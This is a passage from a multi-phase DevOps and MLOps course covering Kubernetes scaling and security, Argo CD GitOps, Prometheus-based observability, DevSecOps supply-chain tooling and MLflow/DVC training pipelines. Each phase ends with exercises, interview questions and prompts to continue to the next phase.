- **Ingress → Gateway API (CRITICAL 2026 Shift):** Community **`kubernetes/ingress-nginx` reached EOL in March 2026** (no security patches!). For all new clusters, adopt **Gateway API (`GatewayClass` → `Gateway` → `HTTPRoute`)** backed by Envoy Gateway, Cilium, Traefik, or AWS Gateway API Controller.
- **Health Probes:** **`startupProbe`** (slow JVM/LLM cold boot!) + **`readinessProbe`** (traffic gating—*never* kill a pod just because DB blipped!) + **`livenessProbe`** (restarts wedged deadlocks only!).

---

<!-- SOURCE: chapters/phase_12_kubernetes/02_part2_scaling_helm_security_eks.md -->

# Phase 12 (Part 2) — Scaling, Helm 4, Security, Delivery Strategies, EKS & Troubleshooting

## 12.3 Autoscaling, Scheduling & Availability (Topics 25–26, 30–31)

- **HPA** (scales replicas on CPU/memory/custom PromQL/queue depth!) + **VPA** (right-sizes CPU/mem requests — aided by K8s `1.38` stable **in-place pod resizing**!).
- **Cluster Autoscaler vs. Karpenter (EKS):** **Karpenter** provisions right-sized EC2/Spot/Graviton/GPU nodes directly in seconds bypassing slow ASG node groups!
- **Scheduling:** `affinity`/`podAntiAffinity` (spread replicas across AZs!), `topologySpreadConstraints`, `taints`/`tolerations` (dedicate GPU nodes strictly to AI pods!).
- **PodDisruptionBudget (`PDB`):** `minAvailable: 1` (or `maxUnavailable: 1`) prevents node drains from dropping 100% of replicas simultaneously!

## 12.4 Helm 4, RBAC, NetworkPolicies & Pod Security (Topics 27–29, 35–36)

- **Helm 4** (Helm 3 security EOL **Feb 10, 2027**!): WASM plugins, `slog` logging, OCI chart registries.
- **RBAC:** Least-privilege `Role`/`RoleBinding` (namespaced!) over `ClusterRole`; dedicated `ServiceAccount` per app (`automountServiceAccountToken: false` when K8s API isn't needed!).
- **NetworkPolicies:** Kubernetes is flat allow-all by default! Apply **default-deny ingress/egress** per namespace, allowing only DNS (UDP/TCP 53), Gateway ingress, and DB/Kafka egress!
- **Pod Security Standards (`restricted`):** Enforce `runAsNonRoot: true`, `allowPrivilegeEscalation: false`, `readOnlyRootFilesystem: true`, `capabilities: { drop: ["ALL"] }`, `seccompProfile: { type: RuntimeDefault }`.
- **Amazon EKS `1.37` Architecture:** Managed control plane across 3 AZs, **VPC CNI** (1 VPC IP/pod → remember Phase 02 `/20` subnets!), **EKS Pod Identity** (simpler successor to IRSA for pod IAM roles!), **CoreDNS**, **EBS CSI driver**, and **stay within standard support (`1.35–1.37`) to avoid `$0.60/hr` extended-support fees!**

## 12.5 Rollout Strategies & Troubleshooting (Topics 32–34, 36)

- **RollingUpdate** (`maxUnavailable: 0, maxSurge: 1` zero downtime) | **Blue-Green** (instant cutover/rollback, 2× compute) | **Canary** (5% → 25% → 100% traffic via Gateway API / Argo Rollouts — Phase 13!).

| Symptom | Usual Root Cause | First Command |
| :--- | :--- | :--- |
| **`CrashLoopBackOff`** | App exception or exit `137` OOM | `kubectl logs <pod> --previous` + `describe pod` |
| **`ImagePullBackOff`** | Bad digest, missing ECR auth/pull secret, arch mismatch | `kubectl describe pod <pod>` |
| **`Pending`** | Insufficient CPU/RAM/GPU, PVC unbound, taint mismatch | `kubectl describe pod <pod>` (Events!) |
| **`502` / `503` on Service** | Selector mismatch or failing `readinessProbe` | `kubectl get endpointslice -l kubernetes.io/service-name=<svc>` |
| **External API slow (~5s)** | `ndots:5` DNS search-domain amplification | Tune `dnsConfig.options` (`ndots: "2"`) |

---

<!-- SOURCE: chapters/phase_12_kubernetes/03_project_12_kubernetes_eks.md -->

# Phase 12 (Part 3) — Industry Project 12: Spring Boot Microservices on Amazon EKS (`projects/phase-12-kubernetes-eks/`)

```mermaid
flowchart LR
    GW["Gateway API (HTTPRoute / TLS 1.3)"] --> SVC["ClusterIP Service (order-service:8081)"]
    SVC --> DEP["Deployment (non-root 10001, readOnlyRootFS, drop ALL, startup/readiness/liveness)"]
    HPA["HPA (2..10 replicas)"] -.-> DEP
    PDB["PDB (minAvailable: 1)"] -.-> DEP
    NP["NetworkPolicy (default-deny + allow GW & PG/Kafka)"] --- DEP
    DEP --> RDS["RDS PG18 Multi-AZ (EKS Pod Identity)"]
```

- **Helm Chart (`charts/order-service/`):** `Chart.yaml`, `values.yaml`, `templates/{deployment,service,hpa,pdb,networkpolicy,httproute,serviceaccount}.yaml` — compliant with **PSS `restricted`**, **Gateway API** (zero retired `ingress-nginx` annotations!), and **Kubernetes `1.38` / EKS `1.37`**.
- **Run Check:** `python scripts/validate_k8s_chart.py`; on a live cluster with Helm 4: `helm lint charts/order-service && helm template order-service charts/order-service`.

---

<!-- SOURCE: chapters/phase_12_kubernetes/04_exercises_and_interviews.md -->

# Phase 12 (Part 4) — Exercises and Interview Preparation

## 12.6 Practical Exercises (Section H)
- **Beginner:** (1) Deploy `order-service` on `kind`/`minikube`/`k3s` and inspect `kubectl describe`; (2) compare `startupProbe`/`readinessProbe`/`livenessProbe`; (3) test `ConfigMap` vs `Secret`; (4) trigger `CrashLoopBackOff` and inspect `--previous` logs.
- **Intermediate:** (5) Render `charts/order-service` with `helm template` and validate via `kubeconform -strict`; (6) prove default-deny `NetworkPolicy` blocks unauthorized pod curls; (7) test `HPA` scaling under synthetic load; (8) write a `PDB` and run `kubectl drain --ignore-daemonsets`.
- **Advanced:** (9) Migrate a legacy `ingress-nginx` manifest to **Gateway API `HTTPRoute`**; (10) test **EKS Pod Identity** reading an AWS secret with zero static keys; (11) verify `restricted` PSS namespace label rejects privileged pods; (12) architect Karpenter `NodePool` mixing Spot/On-Demand + Graviton + GPU tainted nodes!

## 12.7 Interview Preparation (Section I)
1. **Why shouldn't `livenessProbe` hit the database?** A brief DB blip causes Kubernetes to kill *every* app pod simultaneously (retry storm!). Keep DB checks in **`readinessProbe`** (removes pod from Service endpoints safely) and keep `livenessProbe` strictly process-local!
2. **Why is `ingress-nginx` no longer recommended for new clusters?** Community `kubernetes/ingress-nginx` retired in **March 2026** with zero further CVE patches. Standardize on **Gateway API** (`Gateway`, `HTTPRoute`).
3. **Helm 3 vs Helm 4 status?** Helm 4 shipped late 2025 (WASM plugins, `slog`, OCI improvements); **Helm 3 security EOL is Feb 10, 2027**.
4. **Why set `resources.requests` and `limits` carefully on JVM pods?** Scheduler places pods based on **`requests`**; cgroup v2 enforces **`limits.memory`** (OOM `137`). Avoid tight `limits.cpu` on latency-sensitive APIs if CFS/cgroup throttling causes p99 spikes!
5. **EKS Pod Identity vs. IRSA?** Both grant per-pod IAM credentials via STS; **EKS Pod Identity** simplifies multi-cluster trust policies and eliminates per-cluster OIDC provider ARN boilerplate!
6. **How does `etcd` failure impact running pods?** Existing pods keep serving traffic via `kubelet`/`kube-proxy`, **but no scheduling, scaling, secret updates, or mutations work** until `etcd` quorum is restored!
7. **Why do EKS clusters need `/20` subnets?** AWS **VPC CNI** assigns every pod a real VPC ENI IP address; small `/24` subnets exhaust IPs rapidly!
8. **How does `readOnlyRootFilesystem: true` + `drop: [ALL]` + `Seccomp RuntimeDefault` protect clusters?** Blocks runtime tampering, SUID escalation, and unnecessary kernel syscalls—matching PSS `restricted`.

---

<!-- SOURCE: chapters/phase_12_kubernetes/05_phase12_summary_and_references.md -->

# Phase 12 Summary, Checkpoints, and Handoff to Phase 13

- **All 36 of 36 topics completed** (`Kubernetes v1.38`, `EKS 1.37`, `Helm 4`, **Gateway API** replacing retired `ingress-nginx`, Pod Identity, PSS `restricted`, HPA/PDB/NetworkPolicy).
- **Project 12:** `projects/phase-12-kubernetes-eks/`.
- **Handoff to Phase 13:** **Phase 13 — GitOps and Modern Deployment Engineering** closes the deployment loop with **Argo CD**, desired-vs-actual reconciliation, Kustomize/Helm, drift detection, and progressive delivery!

Reply **`CONTINUE TO PHASE 13`** when ready.

---

<!-- SOURCE: chapters/phase_13_gitops/01_part1_gitops_argocd_rollouts.md -->

# Phase 13 — GitOps and Modern Deployment Engineering

> **Verified Phase 13 Baseline (December 2026):**  
> **Argo CD:** **`v3.6.7`** (Dec 15, 2026 — install via `kubectl apply --server-side --force-conflicts`!)  
> **Progressive Delivery:** **Argo Rollouts** (Canary / Blue-Green + Prometheus `AnalysisTemplate`)  
> **Companion Project:** `projects/phase-13-gitops-argocd/`

---

## 13.1 OpenGitOps Principles & Argo CD Architecture (Topics 1–4)

The **4 OpenGitOps Principles:** (1) **Declarative**, (2) **Versioned & Immutable** (Git as single source of truth!), (3) **Pulled Automatically** (cluster pulls — zero inbound cluster-admin CI credentials!), (4) **Continuously Reconciled** (self-heals drift between **desired state** in Git and **actual state** in Kubernetes!).

```mermaid
flowchart LR
    DEV["Developer PR -> CI Builds & Signs Image Digest"] --> GIT["GitOps Config Repo (Kustomize / Helm, Rulesets)"]
    GIT -- "Pull / Poll / Webhook" --> RS["argocd-repo-server (renders Helm / Kustomize)"]
    RS --> CTRL["argocd-application-controller (diff & reconcile loop)"]
    CTRL --> K8S["Kubernetes API (dev / staging / prod)"]
    API["argocd-server (UI / CLI / RBAC / SSO)"] <--> CTRL
    UI["Platform Engineer"] --> API
```

## 13.2 Repo Structure, Sync, Helm/Kustomize, Security & Progressive Delivery (Topics 5–17)

- **Separate App Repo vs. GitOps Repo:** Prevents CI commits from triggering infinite CI loops and separates developer build permissions from production deployment approvals (`CODEOWNERS` on `overlays/prod/`!).
- **`ApplicationSet` > Legacy App-of-Apps:** Generates Argo CD `Application` resources automatically per environment/cluster using generators (`list`, `git`, `clusters`).
- **Sync Policies:** `prune: true` (deletes removed Git resources) + `selfHeal: true` (reverts `kubectl edit` drift!) + **sync waves** (`argocd.argoproj.io/sync-wave: "-1"` deploys CRDs/migrations before apps!).
- **Kustomize vs. Helm:** **Helm** packages reusable charts (`values.yaml`); **Kustomize** overlays environment patches cleanly (`base/` + `overlays/{dev,staging,prod}/`) without templating syntax—and Argo CD renders **both** natively!
- **Rollback Rule:** Always **`git revert <commit>`** and let Argo CD sync—running `argocd app rollback` with `selfHeal: true` immediately fights Git and snaps back!
- **Security (`AppProject`):** Restrict allowed source repos, destination clusters/namespaces, and cluster-scoped resource kinds so Team A cannot deploy `ClusterRole` or touch Team B's namespace.
- **Progressive Delivery (Argo Rollouts):** Shifts traffic `5% → 25% → 50% → 100%` via Gateway API / ALB while querying Prometheus `AnalysisTemplate` (error rate `< 1%`, p99 `< 500ms`)—**auto-aborts and rolls back** if SLOs breach!
- **Troubleshooting:** `OutOfSync` (Git differs from live), `Degraded` (unhealthy pod/probe), `ComparisonError` (bad Helm/Kustomize render in `repo-server` logs), stuck deletion (finalizer).

---

<!-- SOURCE: chapters/phase_13_gitops/02_project_13_gitops_argocd.md -->

# Phase 13 (Part 2) — Industry Project 13: GitHub + Argo CD + Rollouts (`projects/phase-13-gitops-argocd/`)

- **Artifacts:** `argocd/appproject-nexusflow.yaml` (scoped RBAC project), `argocd/applicationset-envs.yaml` (auto-generates `dev`/`staging`/`prod` apps with `selfHeal: true`), `kustomize/base/` + `kustomize/overlays/{dev,staging,prod}/kustomization.yaml`, `rollouts/order-service-rollout.yaml` (Canary 10%→50%→100% + auto-pause!), `scripts/validate_gitops.py`.
- **Approval Flow:** PR changing `kustomize/overlays/prod/kustomization.yaml` digest requires `CODEOWNERS` approval (Phase 03 Ruleset) → Argo CD reconciles automatically!
- **Argo CD `v3.6.7` Install:** `kubectl apply -n argocd --server-side --force-conflicts -f https://raw.githubusercontent.com/argoproj/argo-cd/v3.6.7/manifests/install.yaml`.

---

<!-- SOURCE: chapters/phase_13_gitops/03_exercises_and_interviews.md -->

# Phase 13 (Part 3) — Exercises and Interview Preparation

## 13.3 Exercises (Section H)
- **Beginner:** (1) Install Argo CD `v3.6.7` on `kind`/`k3s`; (2) inspect `OutOfSync` after `kubectl scale`; (3) explain `prune` vs `selfHeal`; (4) compare `base` + `overlays` in `kubectl kustomize`.
- **Intermediate:** (5) Apply `appproject-nexusflow.yaml` and confirm unauthorized namespace sync fails; (6) deploy `applicationset-envs.yaml` generating `dev`/`staging`/`prod`; (7) perform a `git revert` rollback; (8) add a sync-wave `-1` DB migration Job.
- **Advanced:** (9) Wire **Argo Rollouts** Canary + Prometheus `AnalysisTemplate` error-rate abort (Phase 14); (10) enable GitHub commit-signature verification in Argo CD `AppProject`; (11) add Phase 07 CI job updating only `overlays/dev` image digest; (12) troubleshoot a stuck `ComparisonError` via `argocd-repo-server` logs.

## 13.4 Interview Preparation (Section I)
1. **Push CI/CD vs. Pull GitOps?** Push gives external CI runners cluster-admin tokens and misses post-deploy drift; Pull GitOps keeps credentials inside the cluster, eliminates drift continuously, and makes Git the immutable audit log.
2. **Why `git revert` instead of `argocd app rollback`?** With `selfHeal: true`, manual rollback is immediately overwritten by Git's desired state!
3. **Why separate app code and GitOps manifest repos?** Avoids infinite CI loops and enforces least-privilege separation between coding and prod release approval.
4. **How does `ApplicationSet` improve on App-of-Apps?** Generates N `Application` objects declaratively via `list`/`git`/`clusters` generators without hand-maintaining boilerplate YAML per environment.
5. **What does `argocd.argoproj.io/sync-wave` solve?** Deterministic ordering (namespaces/CRDs `-2`, secrets/migrations `-1`, apps `0`, post-checks `1`).
6. **Canary vs. Blue-Green?** Canary exposes a small % of live users first with metric-gated auto-abort (minimal blast radius); Blue-Green runs 2 full stacks for instant swap (2× compute cost!).

---

<!-- SOURCE: chapters/phase_13_gitops/04_phase13_summary_and_references.md -->

# Phase 13 Summary & Handoff to Stage 4 (Phase 14)

- **All 17 of 17 topics completed — Stage 3 Complete (`13/20`)!** (`Argo CD v3.6.7`, OpenGitOps, `ApplicationSet`, `AppProject`, Kustomize overlays, Argo Rollouts Canary).
- **Handoff to Stage 4 — Phase 14 (Monitoring, Logging and Observability):** Next we build the **enterprise observability platform** (Prometheus/PromQL, Grafana, Alertmanager, Loki, ELK, OpenTelemetry, Jaeger, Golden Signals, SLIs/SLOs/SLAs) that powers Argo Rollouts analysis gates!

Reply **`CONTINUE TO PHASE 14`** when ready.

---

<!-- SOURCE: chapters/phase_14_observability/01_part1_observability_promql_slo.md -->

# Phase 14 — Monitoring, Logging and Observability

> **Verified Phase 14 Baseline (December 2026):**  
> **Prometheus:** **`v3.17.0`** (`3.13 LTS` branch — native OTLP & histograms!) | **Grafana:** **`v13.4.1`** | **Loki:** **`v3.7.11`** | **OpenTelemetry Collector:** **`v0.167.0`**  
> **Companion Project:** `projects/phase-14-observability/`

---

## 14.1 Three Pillars + OpenTelemetry Architecture (Topics 1–4, 13–15)

**Monitoring** answers *"Is it broken?"* **Observability** answers *"Why is this specific tenant's checkout slow?"* by correlating **Metrics** (Prometheus), **Logs** (Loki / ELK), and **Distributed Traces** (OTel → Jaeger/Tempo) via a shared **`trace_id`**.

```mermaid
flowchart LR
    APPS["Spring Boot (Micrometer) / FastAPI / Nginx"] -- "OTLP gRPC :4317" --> OTEL["OpenTelemetry Collector v0.167.0"]
    OTEL --> PROM["Prometheus v3.17.0 (Metrics + PromQL)"]
    OTEL --> LOKI["Loki v3.7.11 (Indexed-Label Logs)"]
    OTEL --> JAE["Jaeger / Tempo (Distributed Traces)"]
    PROM & LOKI & JAE --> GRAF["Grafana v13.4.1 (Unified Dashboards + Trace->Log!)"]
    PROM --> AM["Alertmanager (Routing / Deduplication / Silences)"]
    AM --> PAGE["PagerDuty / Slack"]
```

## 14.2 PromQL, Golden Signals, JVM & Infra Metrics, ELK vs. Loki (Topics 5–12, 16–20)

- **Four Golden Signals (Google SRE):** **Latency** (p50/p95/p99, NOT averages!), **Traffic** (`req/s`), **Errors** (`5xx / total`), **Saturation** (CPU/RAM/disk/queue depth/GPU VRAM!).
- **High-Signal PromQL Examples:**
  ```promql
  # 5m error ratio (%)
  sum(rate(http_server_requests_seconds_count{status=~"5.."}[5m]))
    / sum(rate(http_server_requests_seconds_count[5m]))

  # p99 request latency (seconds)
  histogram_quantile(0.99, sum by (le) (rate(http_server_requests_seconds_bucket[5m])))
  ```
- **Cardinality Warning:** **NEVER** put `user_id`, `order_id`, `request_id`, or raw URLs in Prometheus labels — unbounded cardinality OOMs Prometheus! High-cardinality IDs belong in **logs & traces**.
- **ELK vs. Loki:** **Elasticsearch/Logstash/Kibana** indexes full log text (fast ad-hoc search, heavy RAM/storage cost!). **Loki** indexes *only stream labels* (cheaper object storage, great paired with `trace_id` pivots in Grafana!).
- **JVM Metrics (Micrometer):** watch `jvm_memory_used_bytes{area="heap"}`, GC pause rate/duration, HikariCP pending connections, and thread-pool saturation.

## 14.3 SLIs, SLOs, SLAs & Multi-Window Burn-Rate Alerts (Topics 21–24)

| Term | Meaning | Example |
| :--- | :--- | :--- |
| **SLI** | Measured indicator of user experience | % of `/api/v1/orders` returning `< 500` in `< 500ms` |
| **SLO** | Internal reliability target (creates **error budget**!) | **99.9%** monthly (`~43.8 min` downtime budget) |
| **SLA** | Legal/contractual customer commitment with penalties | **99.5%** (strictly looser than internal SLO!) |

**Alert on symptoms (SLO burn rate), NOT noisy causes!** A fast-burn alert (`14.4×` budget consumed over 1h AND 5m) pages immediately; slow burn (`3×` over 6h) opens a ticket during business hours!

---

<!-- SOURCE: chapters/phase_14_observability/02_project_14_observability.md -->

# Phase 14 (Part 2) — Industry Project 14: Enterprise Observability Stack (`projects/phase-14-observability/`)

- **Artifacts:** `docker-compose.yml` (Prometheus `v3.17.0`, Grafana `v13.4.1`, Loki `v3.7.11`, OTel Collector `v0.167.0`, Jaeger, Alertmanager), `prometheus/prometheus.yml`, `prometheus/alerts.yml` (High Error Burn Rate + High p99 Latency + Disk <15% + OOM alert!), `otel/otel-collector-config.yaml`, `alertmanager/alertmanager.yml`, `scripts/validate_obs.py`.
- **Execution:** `docker compose up -d` on a Docker host → Grafana on `127.0.0.1:3000`, Prometheus on `127.0.0.1:9090`, Jaeger on `127.0.0.1:16686`. Offline check: `python scripts/validate_obs.py`.

---

<!-- SOURCE: chapters/phase_14_observability/03_exercises_and_interviews.md -->

# Phase 14 (Part 3) — Exercises and Interview Preparation

## 14.4 Exercises (Section H)
- **Beginner:** (1) Define Golden Signals for `order-service`; (2) write PromQL for 5m req/s and p95 latency; (3) contrast SLI vs SLO vs SLA; (4) explain Counter vs Gauge vs Histogram.
- **Intermediate:** (5) Boot `projects/phase-14-observability` and inspect Prometheus targets & OTel pipeline; (6) trigger `HighErrorBurnRate` alert and confirm Alertmanager deduplication; (7) pivot from a Jaeger trace to Loki log by `trace_id`; (8) tune Loki labels to prevent cardinality explosion.
- **Advanced:** (9) Implement multi-window burn-rate alerts (Google SRE workbook); (10) instrument Phase 02 Spring Boot service with **OpenTelemetry Java Agent** exporting OTLP; (11) wire Prometheus `AnalysisTemplate` into Phase 13 Argo Rollouts Canary; (12) estimate ELK vs Loki 30-day storage cost for 100 GB/day logs.

## 14.5 Interview Preparation (Section I)
1. **Why p95/p99 instead of average latency?** Averages hide tail latency: if 99% take 20ms and 1% take 10s, average looks fine while 1 in 100 checkouts times out!
2. **What causes Prometheus cardinality explosions?** Placing unbounded values (`user_id`, `email`, `request_id`, dynamic paths) in metric labels spawns millions of time series and OOMs RAM.
3. **ELK vs. Loki?** ELK gives full-text inverted-index speed at higher RAM/disk cost; Loki indexes only low-cardinality labels + stores compressed chunks in S3—dramatically cheaper for cloud-native logs.
4. **Why OpenTelemetry instead of vendor SDKs?** Vendor-neutral OTLP instrumentation avoids lock-in—switch backends (Jaeger → Tempo → Datadog → Honeycomb) by changing *only* the OTel Collector exporter config!
5. **Explain error budgets.** If SLO = 99.9%, error budget = 0.1% (~43.8m/mo). When budget is healthy, ship features rapidly; when exhausted, freeze risky launches and invest in reliability!

---

<!-- SOURCE: chapters/phase_14_observability/04_phase14_summary_and_references.md -->

# Phase 14 Summary & Handoff to Phase 15

- **All 24 of 24 topics completed** (`Prometheus v3.17.0`, `Grafana v13.4.1`, `Loki v3.7.11`, `OTel Collector v0.167.0`, PromQL, ELK vs Loki, Jaeger, Golden Signals, SLIs/SLOs/SLAs, burn-rate alerts).
- **Project 14:** `projects/phase-14-observability/`.
- **Handoff to Phase 15:** **Phase 15 — DevSecOps and Software Supply Chain Security** completes Stage 4 with SAST/DAST/SCA, Trivy, OWASP ZAP, Checkov, secret detection, Vault, SBOM, Cosign, IAM/K8s/container hardening, and Policy as Code (Kyverno/OPA)!

Reply **`CONTINUE TO PHASE 15`** when ready.

---

<!-- SOURCE: chapters/phase_15_devsecops/01_part1_devsecops_supply_chain_pac.md -->

# Phase 15 — DevSecOps and Software Supply Chain Security

> **Verified Phase 15 Baseline (December 2026):**  
> **Trivy:** **`v0.77.0`** | **Sigstore Cosign:** **`v3.1.7`** | **Kyverno:** **`v1.20.0`** (**CEL-based policies replace legacy `ClusterPolicy`!**) | **HashiCorp Vault:** **`v2.2.3`** / **OpenBao:** **`v2.7.4`** (Linux Foundation open-source fork, PQC ML-DSA/ML-KEM!)  
> **Companion Project:** `projects/phase-15-devsecops/`

---

## 15.1 Secure SDLC & Automated Security Gates (Topics 1–12)

```mermaid
flowchart LR
    DEV["Pre-Commit / Push Protection / Gitleaks"] --> SAST["SAST: CodeQL v4 + SonarQube"]
    SAST --> SCA["SCA: Trivy fs + Dependency Review"]
    SCA --> IAC["IaC Scan: Checkov + Trivy config"]
    IAC --> IMG["Build + Trivy Image v0.77.0 + SBOM (SPDX/CycloneDX)"]
    IMG --> SIGN["Cosign v3.1.7 Keyless Sign + Attestation"]
    SIGN --> ADM["K8s Admission: Kyverno v1.20 CEL Policy (Enforce!)"]
    ADM --> DAST["Staging DAST: OWASP ZAP"]
```

| Security Layer | Tool | What It Catches |
| :--- | :--- | :--- |
| **Secret Detection** | Gitleaks + GitHub Push Protection | Hardcoded API keys, private keys, JWT secrets |
| **SAST** (static code) | **CodeQL `v4`**, SonarQube `2026.5 LTA` | SQLi, SSRF, XSS, deserialization flaws in source code |
| **SCA** (dependencies) | **Trivy `v0.77.0` `fs`**, Dependabot | CVEs in transitive JARs, `uv.lock`, `npm` |
| **IaC Scanning** | **Checkov**, `trivy config` | Public S3 buckets, `0.0.0.0/0` SSH, unencrypted RDS |
| **Container Scanning** | **Trivy `image`** | OS package & runtime CVEs before registry push |
| **DAST** (live runtime) | **OWASP ZAP** (baseline/API scan on staging!) | Missing headers, auth bypasses, live endpoint injection |

## 15.2 Secrets, SBOM, Signing, Supply Chain & Policy as Code (Topics 13–22)

- **Vault `v2.2.3` / OpenBao `v2.7.4` vs. AWS Secrets Manager:** Vault/OpenBao excel at **dynamic short-lived DB/SSH/PKI secrets** & multi-cloud identity with post-quantum readiness; **AWS Secrets Manager** gives zero-ops AWS-native rotation (used with **External Secrets Operator** syncing into K8s `Secret`s!).
- **SBOM (Software Bill of Materials):** Emit **SPDX** or **CycloneDX** JSON per release (via `trivy image --format cyclonedx` or BuildKit `sbom: true`) so zero-day alerts (`Log4Shell`-style) answer *"which services ship this library?"* in seconds!
- **Image Signing & SLSA:** Sign immutable `@sha256:...` digests via **Cosign `v3.1.7`** keyless OIDC (Sigstore bundles, P-384 support) + **`actions/attest-build-provenance@v4`**.
- **Kyverno `v1.20.0` CEL Policy as Code (Major 2026 Shift!):** Kyverno `v1.20.0` replaces legacy `ClusterPolicy` / `CleanupPolicy` formats with **CEL-based policy resources** (`ValidatingPolicy` under `policies.kyverno.io/v1` — faster, aligned with Kubernetes native `ValidatingAdmissionPolicy`!). Enforce non-root, disallow `:latest`, and verify image signatures **at cluster admission**!

---

<!-- SOURCE: chapters/phase_15_devsecops/02_project_exercises_interviews.md -->

# Phase 15 (Part 2) — Industry Project 15, Exercises & Interview Prep

## 15.3 Enterprise DevSecOps Pipeline (`projects/phase-15-devsecops/`)
- `workflows/devsecops-gate.yml`: Gitleaks + Trivy `v0.77.0` (`fs`, `config`, `image`, CycloneDX SBOM) + Checkov + Cosign `v3.1.7` keyless OIDC signing + staging OWASP ZAP baseline scan (`actions/checkout@v7`, least-privilege `permissions:`).
- `policies/require-nonroot-and-no-latest.yaml`: **Kyverno `v1.20.0` CEL `ValidatingPolicy`** blocking root pods and mutable `:latest` tags!
- `external-secrets/order-service-secret.yaml`: **External Secrets Operator (`ExternalSecret`)** pulling from AWS Secrets Manager / Vault / OpenBao (zero secrets in Git!).
- `scripts/validate_devsecops.py`: offline policy & workflow linter.

## 15.4 Exercises & Interview Prep (Sections H & I)
- **Exercises:** (1) Run `trivy fs .` and generate a CycloneDX SBOM; (2) scan `projects/phase-10-terraform-aws` with Checkov; (3) test Kyverno CEL `ValidatingPolicy` rejecting a `:latest` root pod in `kind`; (4) verify a Cosign `v3.1.7` bundle signature; (5) configure OWASP ZAP baseline against staging `order-service`; (6) integrate External Secrets Operator syncing a secret from OpenBao `v2.7.4`.
- **Interview Q&A:**
  1. **SAST vs DAST vs SCA?** SAST scans *your* source code statically; SCA checks *third-party libraries* for CVEs; DAST probes the *running app* over HTTP.
  2. **Why generate an SBOM per release?** Turns a 48-hour incident scramble during a zero-day CVE into a 10-second inventory query across every deployed artifact.
  3. **What changed in Kyverno `v1.20.0`?** CEL-based policy types (`ValidatingPolicy`) fully replaced legacy `ClusterPolicy` / `CleanupPolicy`, matching native Kubernetes CEL admission.
  4. **HashiCorp Vault vs OpenBao vs AWS Secrets Manager?** Vault (`v2.2.3`) & OpenBao (`v2.7.4`, LF open-source fork) excel at dynamic short-lived credentials across clouds/on-prem; Secrets Manager excels at zero-ops AWS-native rotation.
  5. **Why verify signatures at Kubernetes admission?** Stops compromised registries or manual `kubectl apply` pushes from running unsigned/untrusted images in production!

---

<!-- SOURCE: chapters/phase_15_devsecops/03_phase15_summary_and_references.md -->

# Phase 15 Summary & Handoff to Stage 5 (Phase 16: MLOps!)

- **All 22 of 22 topics completed — Stage 4 Complete (`15/20`)!** (`Trivy v0.77.0`, `Cosign v3.1.7`, `Kyverno v1.20.0` CEL policies, `Vault v2.2.3` / `OpenBao v2.7.4`, SBOM, CodeQL v4, Checkov, OWASP ZAP, ESO).
- **Handoff to Stage 5 — AI Engineering Operations:** Next begins **Phase 16 (MLOps Fundamentals & ML Infrastructure)** → Phase 17 (ML Serving & Drift) → Phase 18 (LLMOps & vLLM) → Phase 19 (RAG, Agents & AgentOps) → Phase 20 (Final Enterprise Capstone & **Consolidated PDF compilation**!).

Reply **`CONTINUE TO PHASE 16`** when ready.

---

<!-- SOURCE: chapters/phase_16_mlops/01_part1_mlops_dvc_mlflow_airflow.md -->

# Phase 16 — MLOps Fundamentals and Machine Learning Infrastructure

> **Verified Phase 16 Baseline (December 2026):**  
> **MLflow:** **`v3.18.2`** (aliases `@champion`/`@challenger` — replaces deprecated Stages!) | **Apache Airflow:** **`v3.4.1`** (decoupled Task SDK `airflow.sdk`, React UI!) | **PyTorch:** **`v2.16.0`** | **DVC:** **`v3.67.1`** | **scikit-learn:** **`v1.10.0`** | **Envs:** `uv 0.13.x`  
> **Companion Project:** `projects/phase-16-mlops-training/`

---

## 16.1 MLOps Lifecycle: Why ML Differs from Traditional Software (Topics 1–10)

Traditional software fails loudly when code breaks (`500`). **ML systems degrade silently** because quality depends on **Code + Data + Hyperparameters + Environment** (`model = f(code, data, params, env)`). **MLOps** brings DevOps reproducibility, CI/CD, versioning, and monitoring to all four axes!

```mermaid
flowchart LR
    RAW["Raw Data (S3 / Warehouse)"] --> DVC["DVC v3.67.1 (Hash Pointer in Git)"]
    DVC --> FEAT["Feature Engineering (Avoid Train/Serve Skew!)"]
    FEAT --> TRN["Training Pipeline (Airflow 3.4 / Kubeflow / PyTorch 2.16 / sklearn 1.10)"]
    TRN --> MLF["MLflow v3.18.2 (Experiment Tracking + Model Registry)"]
    MLF -- "Eval Gate F1 >= 0.80" --> CH["@champion Alias -> Phase 17 Serving!"]
```

- **Data Versioning (DVC `v3.67.1`):** Commits tiny `.dvc` MD5/SHA metadata pointers in Git while storing multi-GB `.parquet`/`.csv` datasets in **S3/object storage** (solving Phase 03's binary limit!).
- **MLflow `v3.18.2`:** Logs params, metrics, model signatures, artifacts, and SHA-256 dataset hashes. **Use `@champion` / `@challenger` model aliases** (legacy `Staging`/`Production` stages are deprecated!).
- **Feature Engineering:** Compute identical features for training and online inference (**Feature Store** like Feast/SageMaker Feature Store) to eliminate **training-serving skew** and **data leakage** (fit scalers strictly on the training split, *never* test data!).

## 16.2 Training, Tuning, Evaluation, Airflow 3 & Kubeflow (Topics 11–20)

- **Reproducibility Mandate:** Pin `uv.lock`, random seeds, exact dataset hash (`dvc.lock`), container image digest, and Git commit SHA.
- **Airflow `v3.4.1` vs. Kubeflow:** **Airflow 3** (Task SDK, React UI, event-driven assets) excels at ETL, tabular retraining schedules, and batch orchestration; **Kubeflow Pipelines** excels at Kubernetes-native distributed GPU training jobs (`PyTorchJob`, `DRA`).
- **Evaluation Gate:** Always compare `@challenger` against current `@champion` on a **held-out slice** (plus fairness/subgroup checks!) before promotion—accuracy alone misleads on imbalanced fraud/churn datasets (**use Precision/Recall/F1/PR-AUC!**).

---

<!-- SOURCE: chapters/phase_16_mlops/02_project_exercises_interviews.md -->

# Phase 16 (Part 2) — Project 16, Exercises & Interview Prep

## 16.3 Project 16: Automated Training & Registry Pipeline (`projects/phase-16-mlops-training/`)
- **Executable stdlib pipeline (`src/train_pipeline.py`):** Loads deterministic churn dataset, computes SHA-256 dataset fingerprint, performs reproducible stratified split, trains logistic regression via gradient descent (zero external deps so it runs anywhere!), evaluates Accuracy/Precision/Recall/F1, enforces `F1 >= 0.80` promotion gate, and writes MLflow-shaped experiment run JSON + `@champion` registry pointer!
- **Companion orchestrators:** `dvc.yaml` (reproducible `prepare → train → evaluate` stages), `dags/nexus_churn_dag.py` (**Airflow `3.4.1` Task SDK** DAG), `pyproject.toml` (`uv` deps for `mlflow>=3.18`, `scikit-learn>=1.10`, `dvc>=3.67`).

## 16.4 Exercises & Interview Prep (Sections H & I)
